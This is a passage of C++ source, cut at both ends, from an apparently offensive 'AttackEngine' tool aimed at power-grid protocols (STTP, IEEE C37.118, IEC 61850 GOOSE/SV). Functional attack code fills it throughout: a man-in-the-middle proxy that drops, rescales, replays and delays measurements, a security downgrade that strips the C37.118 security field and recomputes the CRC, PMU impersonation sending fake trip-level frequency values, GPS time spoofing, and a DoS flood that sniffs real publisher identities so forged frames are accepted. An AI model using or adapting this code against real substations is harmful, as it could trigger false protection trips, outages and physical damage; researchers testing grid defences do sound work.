        uint32_t txCount = 0;
        while (m_running && subDone) {
            float vals[14] = {};
            nextVals(vals);
            auto payload = sttp_atk::make_compact(vals);
            auto resp = sttp_atk::make_resp(sttp_atk::RESP_DATA, sttp_atk::CMD_SUBSCRIBE,
                                             payload.data(), payload.size());
            if (!sttp_atk::tcp_send(client, resp.data(), resp.size())) break;
            ++m_injected; ++txCount;
            drainCmds();
            if (txCount % 50 == 1)
                emit frameCaptured(QByteArray((const char*)payload.data(),(int)payload.size()),
                                   "STTP-FI", 0, (int)vals[0], (int)(vals[12]*1000), "INJ");
            if (sleepUs > 100)
                std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
        }
        ::closesocket(client);
        emit logMessage("INFO", QString("[STTP FalseInject] Client #%1 done — %2 frames sent").arg(clientNum).arg(txCount));
    }
    ::closesocket(listenSock);
    emit logMessage("INFO", "[STTP FalseInject] Publisher stopped");
}

// ─── STTP MITM Proxy ───────────────────────────────────────────────────────
// Intercept STTP traffic: listen on (port+1), connect to real pub at port.
// DATA packets are modified per scenario; other frames forwarded verbatim.
void AttackEngine::runSttpMitmProxy() {
    std::string pubIP = "127.0.0.1";
    uint16_t    pubPort  = m_cfg.sttpPort ? (uint16_t)m_cfg.sttpPort : 9890;
    for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { pubIP = cb.multicastIP; break; }
    uint16_t listenPort = pubPort + 1;

    emit logMessage("INFO", QString("[STTP MITM] Proxy on :%1 → real pub %2:%3")
        .arg(listenPort).arg(QString::fromStdString(pubIP)).arg(pubPort));

    SOCKET listenSock = ::socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listenSock == INVALID_SOCKET) { emit errorOccurred("STTP MITM: socket() failed"); return; }
    int reuse = 1; ::setsockopt(listenSock, SOL_SOCKET, SO_REUSEADDR, (char*)&reuse, sizeof(reuse));
    sockaddr_in laddr{}; laddr.sin_family=AF_INET; laddr.sin_port=htons(listenPort); laddr.sin_addr.s_addr=INADDR_ANY;
    if (::bind(listenSock,(sockaddr*)&laddr,sizeof(laddr)) != 0 || ::listen(listenSock,5) != 0) {
        emit errorOccurred(QString("STTP MITM: cannot bind port %1").arg(listenPort));
        ::closesocket(listenSock); return;
    }

    std::deque<std::vector<uint8_t>> replayBuf; // Scenario 5: replay buffer
    std::deque<std::pair<int64_t,std::vector<uint8_t>>> delayQ; // Scenario 14: delay queue

    while (m_running) {
        fd_set fds; FD_ZERO(&fds); FD_SET(listenSock, &fds);
        struct timeval tv{0, 200000};
        if (::select(0, &fds, nullptr, nullptr, &tv) <= 0) continue;

        SOCKET subSock = ::accept(listenSock, nullptr, nullptr);
        if (subSock == INVALID_SOCKET) continue;
        emit logMessage("INFO", "[STTP MITM] Subscriber connected — connecting to real pub...");

        SOCKET pubSock = sttp_atk::tcp_connect(pubIP, pubPort);
        if (pubSock == INVALID_SOCKET) {
            emit errorOccurred(QString("STTP MITM: cannot connect to pub %1:%2")
                               .arg(QString::fromStdString(pubIP)).arg(pubPort));
            ::closesocket(subSock); continue;
        }
        emit logMessage("INFO", "[STTP MITM] Proxy active");

        std::vector<uint8_t> pubBuf; pubBuf.reserve(65536);
        uint32_t rxData=0, txData=0, nDropped=0, nModified=0;
        bool active = true;

        while (m_running && active) {
            fd_set rfds; FD_ZERO(&rfds); FD_SET(subSock,&rfds); FD_SET(pubSock,&rfds);
            struct timeval tv2{0, 50000};
            if (::select(0, &rfds, nullptr, nullptr, &tv2) < 0) { active=false; break; }

            // Sub → Pub: forward subscriber commands verbatim
            if (FD_ISSET(subSock, &rfds)) {
                uint8_t tmp[4096]; int n = ::recv(subSock,(char*)tmp,sizeof(tmp),0);
                if (n <= 0) { active=false; break; }
                if (!sttp_atk::tcp_send(pubSock, tmp, (size_t)n)) { active=false; break; }
            }

            // Pub → Sub: intercept and optionally modify DATA packets
            if (FD_ISSET(pubSock, &rfds)) {
                uint8_t tmp[65536]; int n = ::recv(pubSock,(char*)tmp,sizeof(tmp),0);
                if (n <= 0) { active=false; break; }
                pubBuf.insert(pubBuf.end(), tmp, tmp+n);

                size_t off = 0;
                while (off < pubBuf.size()) {
                    size_t frameStart = off;
                    uint8_t resp, cmd; size_t payOff, payLen;
                    if (!sttp_atk::parse_resp_frame(pubBuf, off, resp, cmd, payOff, payLen)) {
                        if (off == frameStart) break; // incomplete frame
                        continue;
                    }
                    size_t frameTotalLen = off - frameStart;
                    const uint8_t *pl = pubBuf.data() + payOff;

                    if (resp == sttp_atk::RESP_DATA) {
                        ++rxData; ++m_captured;
                        bool isCompact = (payLen >= 5 && pl[0] == sttp_atk::DPF_COMPACT);
                        float vals[14] = {};
                        if (isCompact) sttp_atk::parse_compact(pl, payLen, vals);

                        bool drop = false;
                        std::vector<uint8_t> outPl(pl, pl+payLen);

                        switch (m_params.scenario) {
                        case Scenario::MsgSuppression:
                            if ((int)(fastRand()%100) < m_params.dropPct)
                                { drop=true; ++m_dropped; ++nDropped; }
                            break;
                        case Scenario::DataManipulation:
                        case Scenario::ManInTheMiddle:
                            if (isCompact && m_params.svScaleFactor != 1.0f) {
                                float sc = m_params.svScaleFactor;
                                // Scale voltage channels (svChannel -1=all, 4=Va,5=Vb,6=Vc)
                                for (int ch : {0,2,4}) {
                                    if (m_params.svChannel == -1 || m_params.svChannel == (ch/2+4))
                                        vals[ch] *= sc;
                                }
                                // Offset frequency
                                vals[12] += m_params.svOffset * 0.01f;
                                outPl = sttp_atk::rewrite_compact(pl, payLen, vals);
                                ++m_modified; ++nModified;
                            }
                            break;
                        case Scenario::ReplayAttack:
                            if ((int)replayBuf.size() >= m_params.replayDepth) replayBuf.pop_front();
                            replayBuf.push_back(std::vector<uint8_t>(pl, pl+payLen));
                            if (!replayBuf.empty() && rxData%5==0) {
                                size_t idx2 = (m_params.replayMode==0) ? 0
                                            : (m_params.replayMode==1) ? replayBuf.size()-1
                                            : (size_t)(fastRand()%replayBuf.size());
                                outPl = replayBuf[idx2];
                                ++m_modified; ++nModified;
                            }
                            break;
                        case Scenario::SequenceManip:
                            if (isCompact) {
                                switch (m_params.sqNumMode) {
                                case 0: std::swap(vals[0],vals[2]); std::swap(vals[1],vals[3]); break; // Va↔Vb
                                case 1: std::swap(vals[0],vals[4]); std::swap(vals[1],vals[5]); break; // Va↔Vc
                                case 2: std::swap(vals[12],vals[13]); break;                          // Freq↔ROCOF
                                default: std::swap(vals[6],vals[8]); std::swap(vals[7],vals[9]); break; // Ia↔Ib
                                }
                                outPl = sttp_atk::rewrite_compact(pl, payLen, vals);
                                ++m_modified; ++nModified;
                            }
                            break;
                        case Scenario::GPSSpoofing:
                            if (isCompact) {
                                float bias = (float)m_params.gpsJumpSec * 0.01f;
                                if (m_params.skewDirection == 1) bias = -bias;
                                vals[12] += bias;              // offset FREQ
                                vals[13]  = bias * 2.0f;       // fake ROCOF
                                outPl = sttp_atk::rewrite_compact(pl, payLen, vals);
                                ++m_modified; ++nModified;
                            }
                            break;
                        case Scenario::TimeSyncAttack:
                            if (isCompact) {
                                // Corrupt ROCOF as timestamp-skew proxy
                                vals[13] = (float)(m_params.timeSkewSec * 10);
                                outPl = sttp_atk::rewrite_compact(pl, payLen, vals);
                                ++m_modified; ++nModified;
                            }
                            break;
                        case Scenario::DelayAttack: {
                            int64_t rel = hires_timestamp_us() + (int64_t)m_params.delayMs*1000;
                            delayQ.push_back({rel, std::vector<uint8_t>(pl, pl+payLen)});
                            drop = true;
                            int64_t now2 = hires_timestamp_us();
                            while (!delayQ.empty() && delayQ.front().first <= now2) {
                                auto &dpl = delayQ.front().second;
                                auto dr = sttp_atk::make_resp(sttp_atk::RESP_DATA, sttp_atk::CMD_SUBSCRIBE,
                                                               dpl.data(), dpl.size());
                                sttp_atk::tcp_send(subSock, dr.data(), dr.size());
                                ++m_injected; ++txData; delayQ.pop_front();
                            }
                            break;
                        }
                        default: break; // pass-through
                        }

                        if (!drop && m_params.scenario != Scenario::DelayAttack) {
                            auto dr = sttp_atk::make_resp(sttp_atk::RESP_DATA, sttp_atk::CMD_SUBSCRIBE,
                                                           outPl.data(), outPl.size());
                            if (!sttp_atk::tcp_send(subSock, dr.data(), dr.size())) { active=false; break; }
                            ++m_injected; ++txData;
                        }
                        if (rxData%50==1)
                            emit frameCaptured(QByteArray((const char*)pl,(int)payLen),
                                               "STTP-MITM",0,(int)rxData,(int)txData,"FWD");
                    } else {
                        // Non-data: forward original frame bytes verbatim
                        if (!sttp_atk::tcp_send(subSock, pubBuf.data()+frameStart, frameTotalLen))
                            { active=false; break; }
                    }
                }
                if (off > 0) pubBuf.erase(pubBuf.begin(), pubBuf.begin()+(ptrdiff_t)off);
            }
        }
        ::closesocket(pubSock); ::closesocket(subSock);
        emit logMessage("INFO", QString("[STTP MITM] Session done — rx=%1 tx=%2 drop=%3 mod=%4")
            .arg(rxData).arg(txData).arg(nDropped).arg(nModified));
    }
    ::closesocket(listenSock);
    emit logMessage("INFO", "[STTP MITM] Proxy stopped");
}

// ── C37.118.2-2024 Security Downgrade (Phase 5.3) ────────────────────────
// Zeros the Secfield word at FRAMESIZE-4 (before the 2-byte CRC at FRAMESIZE-2),
// then recomputes CRC. A PDC that receives a CFG-3 with Sec=0x0000 will accept
// subsequent unsigned DATA frames from the fake PMU.
std::vector<uint8_t> AttackEngine::buildDowngradedCfg3(const std::vector<uint8_t> &raw)
{
    if (raw.size() < 6) return raw;
    std::vector<uint8_t> f = raw;
    uint16_t frameSize = (uint16_t)((f[2]<<8)|f[3]);
    if (frameSize < 6 || (size_t)frameSize > f.size()) return raw;
    f[frameSize-4] = 0x00;
    f[frameSize-3] = 0x00;
    uint16_t crc = crc16_free(f.data(), frameSize - 2);
    f[frameSize-2] = (uint8_t)(crc >> 8);
    f[frameSize-1] = (uint8_t)(crc & 0xFF);
    return f;
}

// 16 – PMU Impersonation (Phase 5.2) ──────────────────────────────────────
// Steps:
//   1. Capture real CFG-2 from the real PMU (or use cached m_c37Cfg.rawCfg2)
//   2. Listen on TCP port 4712 as a fake PMU server
//   3. When PDC connects and sends CMD=0x0005, reply with cached CFG-2
//   4. Stream fake DATA frames with manipulated FREQ/PHASOR values
//   5. Log all PDC connections and CMD frames received
void AttackEngine::runPmuImpersonation() {
    const bool v3 = (m_cfg.type == "C37118_2024" || m_cfg.type == "C37118_2024_TCP");
    uint16_t port = m_cfg.udpPort ? m_cfg.udpPort : 4712;
    uint16_t idcode = m_cfg.cbs.empty() ? 0x0001 : (uint16_t)m_cfg.cbs[0].appID;

    // Step 1: capture real CFG-2 if pmuRealIP is set and we don't have one yet
    if (!m_c37Cfg.valid && !m_params.pmuRealIP.isEmpty()) {
        emit logMessage("INFO", QString("PMU Impersonation: fetching CFG-2 from real PMU %1:%2")
            .arg(m_params.pmuRealIP).arg(m_params.pmuRealPort));
        requestC37Config(m_params.pmuRealIP.toStdString(), m_params.pmuRealPort, v3);
    }

    // Step 2: listen on TCP port as fake PMU.
    // Register CFG callbacks before listen() so TcpSender's per-client CMD reader
    // threads respond to PDC CMD 0x0005 (SEND_CFG-2) and CMD 0x0004 (SEND_CFG-1).
    if (m_c37Cfg.secEnabled)
        emit logMessage("INFO",
            "PMU Impersonation: real CFG has Sec≠0 — serving downgraded CFG-3 (Sec=0x0000)");
    m_tcpTx.setCfgProvider([this]() -> std::vector<uint8_t> {
        if (!m_c37Cfg.valid) return {};
        return m_c37Cfg.secEnabled ? buildDowngradedCfg3(m_c37Cfg.rawCfg2)
                                   : m_c37Cfg.rawCfg2;
    });
    m_tcpTx.setCfg1Provider([this]() -> std::vector<uint8_t> {
        if (!m_c37Cfg.valid) return {};
        return m_c37Cfg.secEnabled ? buildDowngradedCfg3(m_c37Cfg.rawCfg2)
                                   : m_c37Cfg.rawCfg2;
    });
    m_tcpTx.setCmdCallback([this](SOCKET, uint16_t cmd) {
        emit logMessage("INFO", QString("PMU Impersonation: PDC CMD=0x%1")
            .arg(cmd, 4, 16, QChar('0')));
    });
    if (!m_tcpTx.listen(port, m_ifaceIP)) {
        emit errorOccurred(QString("PMU Impersonation: cannot listen on port %1 — "
                                   "port may already be in use.").arg(port));
        return;
    }
    emit logMessage("INFO", QString("PMU Impersonation: listening on %1:%2 — "
                                    "waiting for PDC connections...")
        .arg(QString::fromStdString(m_ifaceIP)).arg(port));

    uint32_t seq = 0;
    uint32_t stNum = 1;

    // Step 4: stream fake DATA frames while checking for PDC CMD frames (via TcpSender)
    while (m_running) {
        auto soc = (uint32_t)(std::chrono::duration_cast<std::chrono::seconds>(
            std::chrono::system_clock::now().time_since_epoch()).count());

        // Build fake DATA frame using parsed CFG layout (or defaults)
        int16_t freq = (int16_t)((int)(fastRand() % 21) - 10);  // ±10 mHz noise around nominal
        int16_t dfreq = 0;

        // Apply DataManip-style mutation to FREQ if enabled
        if (m_params.injectValue == 1) { freq = 32767; dfreq = 32767; }  // trip condition
        else if (m_params.injectValue == 2) { freq = (int16_t)m_params.svStepMagnitude; }

        std::vector<uint8_t> frame;
        if (m_c37Cfg.valid && !m_c37Cfg.rawCfg2.empty()) {
            // Use real idcode from captured CFG-2
            frame = buildC37DataFrame(m_c37Cfg.idcode, soc, seq << 8, freq, dfreq, v3);
        } else {
            frame = buildC37DataFrame(idcode, soc, seq << 8, freq, dfreq, v3);
        }

        m_tcpTx.send(frame.data(), frame.size());
        ++m_injected; ++seq;

        if (seq % 100 == 0) {
            int cur = m_tcpTx.clientCount();
            if (cur > 0)
                emit logMessage("INFO", QString("PMU Impersonation: %1 PDC(s), %2 streaming")
                    .arg(cur).arg(m_tcpTx.streamingCount()));
        }

        if (seq % 50 == 0)
            emit frameCaptured(QByteArray((const char*)frame.data(), (int)frame.size()),
                v3 ? "C37-IMPERSONATE-V3" : "C37-IMPERSONATE-V2",
                idcode, (int)stNum, (int)seq, "INJ");

        // DATA rate: 50 Hz = 20 ms per frame
        std::this_thread::sleep_for(std::chrono::milliseconds(20));
    }
    m_tcpTx.close();
}

// ── 15 – GPS Spoofing (C37.118.2 only) ───────────────────────────────────
//
// C37.118.2 frame layout (all big-endian):
//   [0]      SYNC byte 1 (always 0xAA)
//   [1]      SYNC byte 2 (0x00=DATA, 0x01=HDR, 0x02=CFG1, 0x03=CFG2, 0x04=CMD, 0x06=CFG3)
//   [2-3]    FRAMESIZE
//   [4-5]    IDCODE
//   [6-9]    SOC  (Unix epoch seconds, UTC)
//   [10-13]  FRACSEC (bits 23-0 = fraction; bits 31-28 = MSG_TQ time quality)
//            MSG_TQ: 0=locked, 5=unlocked<1µs, 11=clock fault, 15=fault+no_time
//   [14-15]  STAT (DATA frame only): bit 13 = PMU UTC sync flag (1=synced)
//   ...
//   last 2   CHK (CRC-CCITT-FALSE)
//
// Attack modes:
//   0 = Time Jump:      SOC += ±gpsJumpSec (sudden step, simulates GPS signal hop)
//   1 = Gradual Drift:  SOC += accumulated offset (gpsDriftRateSec per frame)
//   2 = GPS Lock Loss:  FRACSEC MSG_TQ → gpsFinalQuality, STAT bit13 = 0
//   3 = GPS Fault:      FRACSEC MSG_TQ = 11 (fault), SOC frozen at captured value
//   4 = Meaconing:      Replay first captured SOC in every frame (SOC regression)
//
// ── processGPSSpoof — precise implementation per IEEE C37.118.2 standard ─
//
// V2 (2011): FRACSEC[10-13] = 4 bytes
//   bits 31-24 (byte 10): MSG_TQ flags
//     bit 7 = reserved
//     bit 6 = leap second direction (0=add, 1=delete)
//     bit 5 = leap second occurred (set 24h after)
//     bit 4 = leap second pending (set ≤60s before)
//     bits 3-0 = MSG_TQ quality code:
//       0x0=locked, 0x1=<1ns, 0x2=<10ns, 0x3=<100ns, 0x4=<1µs,
//       0x5=<10µs, 0x6=<100µs, 0x7=<1ms, 0x8=<10ms, 0x9=<100ms,
//       0xA=<1s, 0xB=<10s, 0xF=clock fault (not reliable)
//   bits 23-0 (bytes 11-13): fraction of second
//
// V3 (2024): separate fields
//   byte 10 = LEAP_BYTE (bit 6=direction, 5=occurred, 4=pending, 3-0=reserved)
//   bytes 11-13 = FRACSEC (3 bytes, fraction only — NO quality bits here)
//   TIMEQUALITY at offset 16-17 in DATA frame (V3 native, SYNC[1]=0x83)
//     bit 15 = 0 → V3 native: bits 14-12=multiplier(10^n), bits 11-0=uncertainty value
//     Uncertainty (ns) = value × 10^multiplier
//
// STAT_FLAG at bytes 14-15 (both versions):
//   V2: bit 13 = PMU sync (0=synced to UTC, 1=NOT synced — set this on GPS loss)
//   V3: bit 13 = PMU sync (0=uncertainty ≤250ns, 1=exceeds 250ns)
//   bits 15-14 (data error): 00=good, 01=PMU error, 10=test mode, 11=reserved

std::vector<uint8_t> AttackEngine::processGPSSpoof(const uint8_t *d, size_t n) {
    if (n < 16 || d[0] != 0xAA) return std::vector<uint8_t>(d, d + n);
    // Only DATA frames: V2=0x01, V3=0x83
    if (d[1] != 0x01 && d[1] != 0x83) return std::vector<uint8_t>(d, d + n);

    bool v3 = isC37v3(d);
    std::vector<uint8_t> frame(d, d + n);
    uint8_t *f = frame.data();

    uint32_t origSOC = ((uint32_t)f[6]<<24)|((uint32_t)f[7]<<16)|
                       ((uint32_t)f[8]<<8)|f[9];
    uint32_t newSOC = origSOC;

    switch (m_params.gpsMode) {

    case 0: { // Time Jump: sudden SOC step — simulates GPS signal hop/replay
        int sign = (m_params.skewDirection == 1) ? -1 : 1;
        newSOC = (uint32_t)((int64_t)origSOC + sign * m_params.gpsJumpSec);
        emit logMessage("GPS-SPOOF",
            QString("Time Jump: SOC %1→%2 (Δ%3 s)").arg(origSOC).arg(newSOC)
            .arg(sign * m_params.gpsJumpSec));
        break;
    }

    case 1: { // Gradual Drift: incremental offset each frame — simulates oscillator drift
        m_gpsAccumSec += m_params.gpsDriftRateSec;
        newSOC = (uint32_t)((int64_t)origSOC + (int64_t)m_gpsAccumSec);
        // Also degrade quality slightly as drift increases
        break;
    }

    case 2: { // GPS Lock Loss: keep SOC unchanged but degrade time quality
        // Quality set by gpsFinalQuality param (default 0xB = within 10s)
        // SOC is left intact — the receiver "thinks" time may be off
        break;
    }

    case 3: { // GPS Fault: freeze SOC + set fault quality code
        if (!m_gpsSocCaptured) { m_gpsSavedSOC = origSOC; m_gpsSocCaptured = true; }
        newSOC = m_gpsSavedSOC;  // time frozen at capture moment
        emit logMessage("GPS-SPOOF",
            QString("GPS Fault: SOC frozen at %1").arg(m_gpsSavedSOC));
        break;
    }

    case 4: { // Meaconing: replay first captured SOC + FRACSEC (SOC regression)
        uint32_t origFRACSEC = ((uint32_t)f[10]<<24)|((uint32_t)f[11]<<16)|
                               ((uint32_t)f[12]<<8)|f[13];
        if (!m_gpsSocCaptured) {
            m_gpsSavedSOC    = origSOC;
            m_gpsSavedFRACSEC = origFRACSEC;
            m_gpsSocCaptured = true;
        }
        newSOC = m_gpsSavedSOC;
        // Also replay the original FRACSEC so sub-second counter resets too
        f[10] = (m_gpsSavedFRACSEC>>24)&0xFF; f[11] = (m_gpsSavedFRACSEC>>16)&0xFF;
        f[12] = (m_gpsSavedFRACSEC>>8)&0xFF;  f[13] =  m_gpsSavedFRACSEC&0xFF;
        break;
    }

    default: break;
    }

    // Write modified SOC (bytes 6-9)
    f[6]=(newSOC>>24)&0xFF; f[7]=(newSOC>>16)&0xFF;
    f[8]=(newSOC>>8)&0xFF;  f[9]=newSOC&0xFF;

    // ── Apply time quality degradation ───────────────────────────────────
    uint8_t tqCode = (uint8_t)(m_params.gpsFinalQuality & 0x0F);
    if (v3) {
        // V3 (2024): set LEAP_BYTE and TIMEQUALITY
        if (m_params.gpsMode >= 2) {
            // LEAP_BYTE at [10]: set no leap flags for fault modes
            // (clear leap pending/occurred bits to show GPS has no valid time base)
            f[10] = 0x00;
        }
        // TIMEQUALITY at [16-17] for DATA frame
        if (n >= 18) {
            if (m_params.gpsMode == 3) {
                // Clock fault: max representable V3 uncertainty — multiplier=7 (10^7 ns scale),
                // value=0xFFF → uncertainty = 4095 × 10^7 ns ≈ 41 ms (V3 native max)
                f[16] = 0x7F; f[17] = 0xFF;  // bit15=0(V3 native), bits14-12=111=7, bits11-0=0xFFF
            } else if (m_params.gpsMode >= 2) {
                // Degraded: encode gpsFinalQuality as approximate uncertainty
                // tqCode 0xB (10s)→ ~10^10 ns; encode as multiplier=4, value=1000 (10µs level)
                uint8_t mult = (tqCode >= 0xB) ? 7 : (tqCode >= 8) ? 4 : 2;
                f[16] = (uint8_t)(mult << 4) | 0x03;
                f[17] = 0xE8;  // 1000 in low byte
            }
        }
    } else {
        // V2 (2011): FRACSEC byte 10 = MSG_TQ flags (bits 7-4) + quality code (bits 3-0)
        //   Bit 7: leap second direction  Bit 6: leap occurred  Bit 5: leap pending
        //   Bits 3-0: MSG_TQ: 0=locked, 5=<10µs, 7=<1ms, 0xA=<1s, 0xB=<10s, 0xF=fault
        // Also set/clear bits in FRACSEC fraction bytes to signal unlock per C37.118.2:
        //   FRACSEC bit 20 (byte[11] bit 4): clock unlock flag
        //   FRACSEC bit 21 (byte[11] bit 5): clock error flag
        if (m_params.gpsMode == 3) {
            // GPS Fault: MSG_TQ=0xF (fault, time unreliable) + set error+unlock bits
            tqCode = 0x0F;
            f[11] |= 0x30;  // bits 21+20: clock error + unlock
        } else if (m_params.gpsMode == 2) {
            // GPS Lock Loss: MSG_TQ from gpsFinalQuality + set clock unlock bit
            tqCode = (uint8_t)(m_params.gpsFinalQuality & 0x0F);
            f[11] |= 0x10;  // bit 20: clock unlock
        } else if (m_params.gpsMode == 1) {
            // Drift: degrade quality proportional to accumulated drift
            float drift = std::abs(m_gpsAccumSec);
            tqCode = (drift < 1e-6f) ? 0x04 :
                     (drift < 1e-3f) ? 0x07 :
                     (drift < 1.0f)  ? 0x0A : 0x0B;
        }
        f[10] = (f[10] & 0xF0) | (tqCode & 0x0F);
    }

    // ── Set STAT bit 13 (PMU sync lost) for modes 2, 3, 4 ───────────────
    // bit 13 = 1 → PMU is NOT synchronised to UTC (IEC C37.118.2 §6.2.2)
    if (m_params.gpsForceStatDeSync && m_params.gpsMode >= 2 && n >= 16) {
        size_t statOff = 14;
        uint16_t stat = ((uint16_t)f[statOff]<<8)|f[statOff+1];
        stat |= (uint16_t)(1<<13);   // bit13=1 → sync lost / uncertainty >250ns
        f[statOff]   = (stat>>8)&0xFF;
        f[statOff+1] = stat&0xFF;
    }

    // ── Recalculate CRC-CCITT ─────────────────────────────────────────────
    if (n >= 4) {
        uint16_t crc = crc16_ccitt(f, n - 2);
        f[n-2] = (crc>>8)&0xFF; f[n-1] = crc&0xFF;
    }

    ++m_modified;
    return frame;
}

// ── Injection-only attack loops ───────────────────────────────────────────

// 03 – DoS: 4 modes × 2 layers (L2 Npcap / L3 UDP)
// dosMode: 0=MalformedFlood  1=SubscriptionStorm
//          2=ChannelKnockout 3=ChannelOverload
//
// Modes 2 & 3 first SNIFF one real publisher frame to extract the exact
// svID / gocbRef / AppID / dst-MAC — so injected frames are accepted by
// the subscriber regardless of what the config file says.
void AttackEngine::runDoSFlood() {
    if (isSttpProto(m_cfg.type)) { runSttpDoS(); return; }
    if (m_cfg.cbs.empty()) {
        emit errorOccurred("DoS: no protocol CBs configured — select a protocol first.");
        return;
    }

    const bool isGoose  = (m_cfg.type == "GOOSE" || m_cfg.type == "GOOSE_HMAC" || m_cfg.type == "GOOSE_PQ");
    const bool needsAuthTrailer = (m_cfg.type == "GOOSE_HMAC" || m_cfg.type == "GOOSE_PQ");
    const bool isL2     = (m_cfg.layer == "L2");
    const int  mode     = m_params.dosMode;
    const int  chan     = m_params.svChannel;   // -1=all, 0–7=specific channel

    // Effective flood rate / burst — apply stealth level rate reduction
    int effectiveRate = std::max(1, m_params.floodRatePps * m_params.intensityPct / 100);
    int sleepUs  = (effectiveRate > 0) ? (1000000 / effectiveRate) : 0;
    sleepUs      = stealthSleepUs(sleepUs, m_params.stealthLevel);
    int burstSize = 1;
    if (sleepUs <= 0)       burstSize = 64;
    else if (sleepUs <= 10) burstSize = 16;
    else if (sleepUs <= 50) burstSize = 4;

    uint32_t frameCount = 0;
    uint32_t stNum = (fastRand() % 60000) + 1000;
    uint32_t sqNum = 0;
    // SV smpCnt: continue from last captured value if available (Phase 3.2)
    uint16_t smpCnt = m_lastSmpCntValid.load() ? m_lastSmpCnt.load() : 0;
    // SV wraps at smpRate × periodsPerSecond; use 4000 (80 smp/cyc × 50 Hz) as default
    const uint16_t SMP_WRAP = 4000;

    uint16_t useAppId = m_params.targetAppId ? m_params.targetAppId : m_cfg.cbs[0].appID;

    // ── Real identity (updated by sniff for modes 2 & 3) ─────────────────
    std::string realCbName = m_cfg.cbs[0].name;
    std::string realDatSet = m_cfg.cbs[0].datSet;
    std::string realGoId   = "";   // GoID (tag 0x83) sniffed from real publisher
    uint8_t     realDstMac[6];
    derive_multicast_mac(realDstMac, useAppId, isGoose);
    int realVlanPri = m_cfg.cbs[0].vlanPri;
    int realVlanID  = m_cfg.cbs[0].vlanID;

    // ── Helper: extract CB identity (gocbRef/svID, datSet, GoID) from APDU ─
    // Returns true if a valid CB name was found.
    auto parseCbIdentity = [&](const uint8_t *apdu, size_t apduLen) -> bool {
        if (apduLen < 4) return false;
        std::string name, datSet;
        if (isGoose && apdu[0] == 0x61) {
            // GOOSE APDU TLV layout (IEC 61850-8-1):
            //   0x80=gocbRef  0x81=timeAllowedToLive  0x82=datSet  0x83=goID
            size_t inner = 1;
            ber_decode_length(apdu, inner);
            size_t vLen = 0;
            int off = findTlv(apdu, apduLen, inner, 0x80, vLen);
            if (off >= 0 && vLen > 0) name.assign((const char*)apdu + off, vLen);
            off = findTlv(apdu, apduLen, inner, 0x82, vLen);   // datSet (was wrongly 0x81)
            if (off >= 0 && vLen > 0) datSet.assign((const char*)apdu + off, vLen);
            // Extract GoID (tag 0x83) so strict IEDs accept injected frames
            off = findTlv(apdu, apduLen, inner, 0x83, vLen);
            if (off >= 0 && vLen > 0) realGoId.assign((const char*)apdu + off, vLen);
        } else if (!isGoose && apdu[0] == 0x60) {
            // SV: navigate 0x60 → noASDU → 0xA2 → 0x30 → 0x80=svID, 0x82=datSet
            size_t idx = 1;
            ber_decode_length(apdu, idx);
            size_t dummy = 0;
            int off = findTlv(apdu, apduLen, idx, 0x80, dummy);
            if (off >= 0) idx = (size_t)off + dummy;
            size_t a2Len = 0;
            int a2Off = findTlv(apdu, apduLen, idx, 0xA2, a2Len);
            if (a2Off < 0) return false;
            size_t asduLen = 0;
            int asduOff = findTlv(apdu, apduLen, (size_t)a2Off, 0x30, asduLen);
            if (asduOff < 0) return false;
            size_t vLen = 0;
            off = findTlv(apdu, apduLen, (size_t)asduOff, 0x80, vLen);
            if (off >= 0 && vLen > 0) name.assign((const char*)apdu + off, vLen);
            off = findTlv(apdu, apduLen, (size_t)asduOff, 0x82, vLen);
            if (off >= 0 && vLen > 0) datSet.assign((const char*)apdu + off, vLen);
        }
        if (name.empty()) return false;
        realCbName = name;
        if (!datSet.empty()) realDatSet = datSet;
        return true;
    };

    // ── Modes 2 & 3: sniff one real publisher frame ───────────────────────
    if (mode == 2 || mode == 3) {
        emit logMessage("INFO", "DoS: Sniffing real publisher frame to extract identity (up to 3s)...");
        std::mutex      sniffMtx;
        std::condition_variable sniffCV;
        bool sniffDone = false;

        if (isL2) {
#ifdef HAS_NPCAP
            L2Receiver sniffRx;
            std::string filter = isGoose ? "ether proto 0x88b8" : "ether proto 0x88ba";
            sniffRx.start(m_ifaceName, filter,
                [&](const uint8_t *d, size_t n) {
                    std::lock_guard<std::mutex> lk(sniffMtx);
                    if (sniffDone) return;
                    FrameHdr h;
                    if (!parseHdr(d, n, h)) return;
                    if (h.apduOff >= n) return;
                    // Grab real dst MAC, AppID, VLAN
                    std::memcpy(realDstMac, h.dstMac, 6);
                    if (h.appId) useAppId = h.appId;
                    if (h.hasVlan) {
                        realVlanPri = (h.vlanTci >> 13) & 0x7;
                        realVlanID  =  h.vlanTci & 0xFFF;
                    }
                    if (parseCbIdentity(d + h.apduOff, n - h.apduOff)) {
                        sniffDone = true;
                        sniffCV.notify_one();
                    }
                }, m_ifaceDesc);
            { std::unique_lock<std::mutex> lk(sniffMtx);
              sniffCV.wait_for(lk, std::chrono::seconds(3), [&]{ return sniffDone; }); }
            sniffRx.stop();
#endif
        } else {
            // L3: SPDU header is fixed 38 bytes; AppID at bytes 34-35; APDU at byte 38
            UdpReceiver sniffRx;
            std::vector<std::string> mcastIPs;
            for (auto &cb : m_cfg.cbs)
                if (!cb.multicastIP.empty()) mcastIPs.push_back(cb.multicastIP);
            uint16_t sniffPort = (m_cfg.udpPort != 0) ? m_cfg.udpPort : 102;
            sniffRx.start(mcastIPs, sniffPort,
                [&](const uint8_t *d, size_t n, const std::string &) {
                    std::lock_guard<std::mutex> lk(sniffMtx);
                    if (sniffDone || n < 40) return;
                    uint16_t appId = ((uint16_t)d[34] << 8) | d[35];
                    if (appId) useAppId = appId;
                    if (parseCbIdentity(d + 38, n - 38)) {
                        sniffDone = true;
                        sniffCV.notify_one();
                    }
                }, m_ifaceIP);
            { std::unique_lock<std::mutex> lk(sniffMtx);
              sniffCV.wait_for(lk, std::chrono::seconds(3), [&]{ return sniffDone; }); }
            sniffRx.stop();
        }

        if (sniffDone)
            emit logMessage("INFO", QString("DoS: Identity acquired — '%1' AppID=0x%2")
                .arg(QString::fromStdString(realCbName))
                .arg(useAppId, 4, 16, QChar('0')));
        else
            emit logMessage("WARN", "DoS: No real publisher frame detected in 3s — "
                            "using config identity (subscriber may ignore frames).");
    }

    // ── Payload builder — uses sniffed identity for modes 2/3 ────────────
    auto makePayload = [&]() -> std::vector<uint8_t> {
        // Mode 0: malformed truncated APDU — correct outer tag per protocol
        if (mode == 0) {
            if (isGoose)
